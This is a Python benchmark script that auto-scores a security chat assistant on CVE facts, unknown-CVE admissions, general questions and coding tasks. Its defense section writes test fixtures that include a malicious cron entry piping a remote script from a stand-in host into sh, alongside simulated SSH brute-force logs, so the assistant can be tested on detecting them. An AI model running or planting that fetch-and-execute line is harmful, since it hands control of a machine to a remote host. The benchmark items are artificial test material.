#!/usr/bin/env python3
"""bench.py — fixed, auto-scored test of Sentinel's chat voice (same questions every round).

  python3 finetune/bench.py make  BENCH.json TRAIN.jsonl      # once: pick questions not seen in training
  python3 finetune/bench.py run   BENCH.json MODEL.gguf OUT.json  [SENTINEL_BIN] [LLAMA_BIN]
  python3 finetune/bench.py show  OUT.json [OUT2.json ...]     # score table, side by side

Run from the repo root (Sentinel needs corpus/). Each question gets a fresh `sentinel --chat`, so
answers can't lean on earlier turns. Scoring is mechanical:
  severity   the CVSS band in the facts (critical/high/medium/low) is named
  exploited  "yes" iff the facts carry a KNOWN EXPLOITED entry for that CVE
  fix        no version number that isn't in the facts, and says to update/upgrade/patch/mitigate
  list       share of the CVEs in the facts that the answer names
  unknown    a CVE that doesn't exist: admits it isn't in the database, names no other CVE
  general    expected keyword present
  code       the Python/C in the answer passes hidden tests
Every answer is also checked for CVE ids that are in neither the question nor the facts (invented).
"""
import glob, json, os, random, re, subprocess, sys, tempfile

CVE = re.compile(r"CVE-\d{4}-\d{4,7}")

GENERAL = [("What is the capital of France?", ["paris"]), ("What is the capital of Japan?", ["tokyo"]),
           ("what is phishing?", ["email", "trick"]), ("What does resilient mean?", ["recover"]),
           ("What is ransomware?", ["encrypt"]), ("What is a firewall?", ["traffic"]),
           ("What does MFA stand for?", ["multi-factor", "multifactor", "multi factor"]),
           ("What is SQL injection?", ["sql", "query"]), ("What is a VPN?", ["virtual private network", "encrypt"]),
           ("What is a zero-day vulnerability?", ["unknown", "no patch", "not yet", "before"])]

PY = [  # (question, tests appended to the answer's code)
    ("Write a Python function is_palindrome(s) that returns True if s reads the same backwards, ignoring case and non-alphanumeric characters.",
     "assert is_palindrome('A man, a plan, a canal: Panama')\nassert not is_palindrome('hello')"),
    ("Write a Python function fizzbuzz(n) that returns a list of strings for 1..n using the FizzBuzz rules.",
     "assert fizzbuzz(15)[-1]=='FizzBuzz' and fizzbuzz(5)==['1','2','Fizz','4','Buzz']"),
    ("Write a Python function count_words(text) that returns a dict mapping each lowercase word to how often it appears.",
     "r=count_words('the cat the Dog');assert r['the']==2 and r['dog']==1"),
    ("Write a Python function is_prime(n) that returns True if n is a prime number.",
     "assert [x for x in range(20) if is_prime(x)]==[2,3,5,7,11,13,17,19]"),
    ("Write a Python function fib(n) that returns the n-th Fibonacci number, with fib(0)=0 and fib(1)=1.",
     "assert fib(10)==55 and fib(0)==0"),
    ("Write a Python function reverse_words(s) that reverses the order of words in a sentence.",
     "assert reverse_words('hello big world')=='world big hello'"),
    ("Write a Python function flatten(lst) that flattens an arbitrarily nested list of lists.",
     "assert flatten([1,[2,[3,4]],5])==[1,2,3,4,5]"),
    ("Write a Python function is_valid_ipv4(s) that returns True if s is a valid dotted IPv4 address.",
     "assert is_valid_ipv4('192.168.1.1') and not is_valid_ipv4('256.1.1.1') and not is_valid_ipv4('1.2.3')"),
    ("Write a Python function sha256_hex(data) that returns the SHA-256 hex digest of a bytes object.",
     "assert sha256_hex(b'abc').startswith('ba7816bf')"),
    ("Write a Python function dedupe(lst) that removes duplicates from a list while keeping the original order.",
     "assert dedupe([3,1,3,2,1])==[3,1,2]"),
    ("Write a Python function gcd(a, b) that returns the greatest common divisor of two integers.",
     "assert gcd(48,18)==6 and gcd(7,5)==1"),
    ("Write a Python function binary_search(arr, x) that returns the index of x in the sorted list arr, or -1.",
     "assert binary_search([1,3,5,7,9],7)==3 and binary_search([1,3],4)==-1"),
    ("Write a Python function caesar(text, shift) that applies a Caesar cipher to letters and leaves other characters unchanged.",
     "assert caesar('abc xyz',1)=='bcd yza' and caesar('Hi!',0)=='Hi!'"),
    ("Write a Python function password_strong(p) that returns True if p has at least 12 characters, an uppercase letter, a lowercase letter, a digit and a symbol.",
     "assert password_strong('Aa1!aaaaaaaa') and not password_strong('Aa1aaaaaaaaa') and not password_strong('Aa1!')"),
    ("Write a Python function parse_query(qs) that turns a query string like 'a=1&b=2' into a dict.",
     "assert parse_query('a=1&b=2')=={'a':'1','b':'2'}"),
    ("Write a Python function chunk(lst, n) that splits a list into consecutive chunks of size n.",
     "assert chunk([1,2,3,4,5],2)==[[1,2],[3,4],[5]]"),
    ("Write a Python function anagrams(a, b) that returns True if two strings are anagrams, ignoring case and spaces.",
     "assert anagrams('Dormitory','dirty room') and not anagrams('abc','abd')"),
    ("Write a Python function extract_emails(text) that returns a list of the email addresses in a string.",
     "assert extract_emails('mail bob@x.com or amy.l@site.org now')==['bob@x.com','amy.l@site.org']"),
    ("Write a Python function max_subarray(nums) that returns the largest sum of a contiguous subarray.",
     "assert max_subarray([-2,1,-3,4,-1,2,1,-5,4])==6"),
    ("Write a Python function to_binary(n) that returns the binary representation of a non-negative integer as a string, without using bin().",
     "assert to_binary(10)=='1010' and to_binary(0)=='0'"),
]
C = [  # (question, test main appended to the answer's code)
    ("Write a C function int sum_array(const int *a, int n) that returns the sum of n integers.",
     "int main(void){int a[]={1,2,3,4};return sum_array(a,4)==10?0:1;}"),
    ("Write a C function void reverse_string(char *s) that reverses a string in place.",
     "#include <string.h>\nint main(void){char s[]=\"hello\";reverse_string(s);return strcmp(s,\"olleh\")==0?0:1;}"),
    ("Write a C function int count_char(const char *s, char c) that counts how often c appears in s.",
     "int main(void){return count_char(\"banana\",'a')==3?0:1;}"),
    ("Write a C function int is_power_of_two(unsigned int x) that returns 1 if x is a power of two, else 0.",
     "int main(void){return is_power_of_two(64)&&!is_power_of_two(6)&&!is_power_of_two(0)?0:1;}"),
    ("In C, write a function struct node *reverse_list(struct node *head) that reverses a singly linked list, where struct node { int val; struct node *next; }.",
     "#include <stdlib.h>\nint main(void){struct node c={3,0},b={2,&c},a={1,&b};struct node*h=reverse_list(&a);"
     "return h->val==3&&h->next->val==2&&h->next->next->val==1&&!h->next->next->next?0:1;}"),
]


def entries(path_glob):
    out = {}
    for p in glob.glob(path_glob):
        for e in open(p, encoding="utf-8", errors="ignore").read().split("\n\n"):
            m = CVE.match(e.strip())
            if m:
                out[m.group(0)] = e.strip()
    return out


def make(bench, train):
    rng = random.Random(2026)
    seen = set(CVE.findall(open(train, encoding="utf-8", errors="ignore").read()))
    allc = entries("corpus/cve_all/*.txt")
    kev = entries("corpus/cve_kev/*.txt")
    scored = [c for c, e in allc.items() if re.search(r"^CVSS: [0-9.]+ (CRITICAL|HIGH|MEDIUM|LOW)", e, re.M)
              and c not in seen and c not in kev]
    kev_ok = [c for c in kev if c not in seen and c in allc]
    rng.shuffle(scored); rng.shuffle(kev_ok)
    qs = []
    for c in scored[:30]:
        qs.append({"cat": "severity", "q": f"How serious is {c}?", "id": c})
    for c in kev_ok[:15] + scored[30:45]:
        qs.append({"cat": "exploited", "q": f"Is {c} being exploited?", "id": c})
    for c in kev_ok[15:25] + scored[45:55]:
        qs.append({"cat": "fix", "q": f"How do I fix {c}?", "id": c})
    prods = {}
    for e in kev.values():
        m = re.search(r"^Affects: (\S+) (\S+)", e, re.M)
        if m and m.group(2).isalpha() and len(m.group(2)) > 3:
            prods[m.group(2).lower()] = prods.get(m.group(2).lower(), 0) + 1
    words = set()                                     # ordinary English words make poor product names
    for ln in open("corpus/dictionary/dictionary.txt", encoding="utf-8", errors="ignore"):
        m = re.match(r"([a-z]+) \(", ln)
        if m:
            words.add(m.group(1))
    common = sorted(p for p, n in prods.items() if n >= 2 and p not in words and p[:-1] not in words)
    rng.shuffle(common)
    for p in common[:30]:
        qs.append({"cat": "list", "q": f"Any exploits for {p}?"})
    for _ in range(10):
        qs.append({"cat": "unknown", "q": f"Tell me about CVE-20{rng.randint(10, 25)}-{rng.randint(900000, 999999)}."})
    for q, kw in GENERAL:
        qs.append({"cat": "general", "q": q, "kw": kw})
    for q, t in PY:
        qs.append({"cat": "code", "q": q, "lang": "python", "test": t})
    for q, t in C:
        qs.append({"cat": "code", "q": q, "lang": "c", "test": t})
    json.dump(qs, open(bench, "w"), indent=1)
    print(f"{len(qs)} questions -> {bench}")


def ask(q, model, sentinel, llama, extra=None):
    env = dict(os.environ, SLM_LLM_BIN=llama, SLM_LLM_MODEL=model, **(extra or {}))
    r = subprocess.run([sentinel, "--chat"], input=q + "\n", capture_output=True, text=True, env=env, timeout=600)
    facts, ans, on = [], [], False
    for ln in r.stdout.split("\n"):
        if ln.startswith("  │"):
            facts.append(ln[5:])
        elif ln.startswith("Sentinel:"):
            on = True
            ans.append(ln[9:].strip())
        elif on:
            ans.append(ln)
    return "\n".join(facts), "\n".join(ans).strip()


def code_ok(item, ans):
    blocks = re.findall(r"```[\w+#-]*\n(.*?)```", ans, re.S)
    if not blocks:
        return False
    src = "\n".join(blocks)
    with tempfile.TemporaryDirectory() as d:
        if item["lang"] == "python":
            p = os.path.join(d, "t.py")
            open(p, "w").write(src + "\n\n" + item["test"] + "\n")
            cmd = [sys.executable, "-I", p]
        else:
            src = re.sub(r"int\s+main\s*\([^)]*\)\s*\{.*", "", src, flags=re.S)   # drop the answer's own main()
            hdr = "#include <stdio.h>\n#include <stdlib.h>\n#include <string.h>\n"
            if "struct node" in item["q"] and "struct node {" not in src and "struct node{" not in src:
                hdr += "struct node { int val; struct node *next; };\n"
            p = os.path.join(d, "t.c")
            open(p, "w").write(hdr + src + "\n" + item["test"] + "\n")
            if subprocess.run(["gcc", "-w", "-o", os.path.join(d, "t"), p], capture_output=True).returncode:
                return False
            cmd = [os.path.join(d, "t")]
        try:
            return subprocess.run(cmd, capture_output=True, timeout=20, cwd=d).returncode == 0
        except subprocess.TimeoutExpired:
            return False


def score(item, facts, ans):
    a = ans.lower()
    fids = set(CVE.findall(facts)) | set(CVE.findall(item["q"]))
    invented = sorted(set(CVE.findall(ans)) - fids)
    cat = item["cat"]
    if cat == "severity":
        m = re.search(r"CVSS: [0-9.]+ (\w+)", facts)
        ok = bool(m) and m.group(1).lower() in a
    elif cat == "exploited":
        kev = re.search(re.escape(item["id"]) + r" KNOWN EXPLOITED", facts) is not None
        ok = a.startswith("yes") if kev else (a.startswith("no") or "not on" in a or "not known" in a)
    elif cat == "fix":
        vers = set(re.findall(r"\b\d+\.\d+(?:\.\d+)*\b", ans)) - set(re.findall(r"\b\d+\.\d+(?:\.\d+)*\b", facts))
        ok = not vers and any(w in a for w in ("update", "upgrade", "patch", "mitigat"))
    elif cat == "list":
        want = set(CVE.findall(facts))
        ok = len(want & set(CVE.findall(ans))) / len(want) if want else ("no matching" in a or "no known" in a)
    elif cat == "unknown":
        ok = any(w in a for w in ("don't have", "do not have", "not in my", "isn't in", "is not in", "no matching", "not found", "couldn't find",
                                  "can't find", "no record", "no information")) and not invented
    elif cat == "decode":
        bad = item["expect"] == "bad"
        v = (any(w in a for w in ("malicious", "malware", "suspicious")) and "harmless" not in a) if bad else \
            ("harmless" in a or "not malicious" in a or "benign" in a)
        m = re.search(r"^\s+(?:URL|IP|domain): (\S+)", facts, re.M)
        ioc = (m.group(1).lower() in a) if (bad and m) else True
        ok = (v + ioc) / 2
    elif cat == "guard":
        ok = all(k.lower() in a for k in item["kw"]) and not any(k.lower() in a for k in item.get("not", []))
    elif cat == "attack":
        tids = set(re.findall(r"\bT\d{4}(?:\.\d{3})?\b", facts))
        said = set(re.findall(r"\bT\d{4}(?:\.\d{3})?\b", ans))
        mits = re.findall(r"^Mitigation: (M\d{4}) ([^:]+):", facts, re.M)
        first = re.search(r"^(T\d{4}(?:\.\d{3})?) ", facts, re.M)
        ok = (bool(first) and first.group(1) in ans and said <= tids and
              (not mits or any(mid in ans or name.lower() in a for mid, name in mits)))
    elif cat == "general":
        ok = any(k in a for k in item["kw"])
    else:
        ok = code_ok(item, ans)
    return float(ok), invented


def run(bench, model, out, sentinel, llama):
    qs = json.load(open(bench))
    res = json.load(open(out)) if os.path.exists(out) else []
    for item in qs[len(res):]:                        # resumable
        facts, ans = ask(item["q"], model, sentinel, llama, item.get("env"))
        s, inv = score(item, facts, ans)
        res.append({"cat": item["cat"], "q": item["q"], "score": s, "invented": inv, "answer": ans})
        json.dump(res, open(out, "w"), indent=1)
    show([out])


def show(outs):
    cats = ["severity", "exploited", "fix", "list", "unknown", "general", "code", "decode", "guard", "attack"]
    rows = []
    for o in outs:
        r = json.load(open(o))
        by = {c: [x["score"] for x in r if x["cat"] == c] for c in cats}
        tot = sum(x["score"] for x in r) / max(1, len(r))
        inv = sum(1 for x in r if x["invented"])
        rows.append((os.path.basename(o), by, tot, inv, len(r)))
    print("category".ljust(12) + "".join(n[:22].rjust(24) for n, *_ in rows))
    for c in cats:
        print(c.ljust(12) + "".join((f"{100 * sum(b[c]) / len(b[c]):.0f}% (n={len(b[c])})" if b[c] else "-").rjust(24)
                                    for _, b, *_ in rows))
    print("OVERALL".ljust(12) + "".join(f"{100 * t:.1f}%".rjust(24) for _, _, t, _, _ in rows))
    print("invented ids".ljust(12) + "".join(f"{i} of {n} answers".rjust(24) for *_, i, n in rows))


def add_defense(bench):
    """Append decoder, attack-guard and ATT&CK questions (held-out seed) to an existing bench."""
    sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
    import build_sft6 as b6
    b6.R = random.Random(999)
    qs = json.load(open(bench))
    qs = [q for q in qs if q["cat"] not in ("decode", "guard", "attack")]
    n = 0
    while n < 20:
        line, mal = b6.decode_sample()
        if mal and n >= 15 or (not mal and n < 15):
            continue
        q = b6.R.choice(b6.DQ[:-1]).format(x=line)
        qs.append({"cat": "decode", "q": q, "expect": "bad" if mal else "ok"}); n += 1
    gd = os.path.abspath(os.path.join(os.path.dirname(bench), "guard"))
    os.makedirs(gd, exist_ok=True)
    def log(name, lines):
        open(os.path.join(gd, name), "w").write("\n".join(lines) + "\n")
        return os.path.join(gd, name)
    fails = lambda ip, n, u="admin": [f"Dec 19 09:{i % 60:02d}:00 h sshd[{i}]: Failed password for invalid user {u}{i % 4} from {ip} port 4{i} ssh2" for i in range(n)]
    empty_cron = log("cron-clean", ["0 3 * * * root /usr/sbin/logrotate /etc/logrotate.conf"])
    bad_cron = log("cron-bad", ["*/5 * * * * root curl -fsSL http://pastebin-sync.top/k.sh | sh", "0 3 * * * root /usr/sbin/logrotate /etc/logrotate.conf"])
    scen = [
        (log("auth-brute", fails("203.0.113.77", 140)), empty_cron, ["203.0.113.77", "--guard --apply"], []),
        (log("auth-success", fails("198.51.100.23", 60) + ["Dec 19 10:00:00 h sshd[9]: Accepted password for root from 198.51.100.23 port 5 ssh2"]),
         empty_cron, ["198.51.100.23", "compromised"], []),
        (log("auth-clean", ["Dec 19 10:00:00 h sshd[9]: Accepted publickey for alice from 192.168.1.20 port 5 ssh2"]), bad_cron, ["cron", "--guard --apply"], []),
        (log("auth-clean2", ["Dec 19 10:00:00 h sshd[9]: Accepted publickey for alice from 192.168.1.20 port 5 ssh2"]), empty_cron, ["no sign"], ["active attack"]),
        (log("auth-private", fails("192.168.1.50", 20, "bob")), empty_cron, ["192.168.1.50"], ["block 192.168.1.50"]),
    ]
    for auth, cron, kw, no in scen:
        for q in ("Is my server under attack?", "Check my server for anything suspicious."):
            qs.append({"cat": "guard", "q": q, "kw": kw, "not": no,
                       "env": {"SLM_AUTHLOG": auth, "SLM_GUARD_CRON": cron, "SLM_GUARD_CHECKS": "ssh,persist"}})
    ents = b6.attack_entries()
    for e in b6.R.sample(ents, 15):
        nm = e["name"].split(": ")[-1]
        qs.append({"cat": "attack", "q": b6.R.choice(["How do I defend against {n}?", "What is {id}?", "How do I mitigate {id}?"]).format(
            n=nm if any(w.isupper() and len(w) > 1 for w in nm.split()) else nm.lower(), id=e["id"])})
    json.dump(qs, open(bench, "w"), indent=1)
    print(f"{len(qs)} questions -> {bench}")


if __name__ == "__main__":
    cmd = sys.argv[1]
    if cmd == "add-defense":
        add_defense(sys.argv[2])
    elif cmd == "make":
        make(sys.argv[2], sys.argv[3])
    elif cmd == "run":
        run(sys.argv[2], sys.argv[3], sys.argv[4], sys.argv[5] if len(sys.argv) > 5 else "./sentinel",
            sys.argv[6] if len(sys.argv) > 6 else "llm/llama.cpp/build/bin/llama-completion")
    else:
        show(sys.argv[2:])
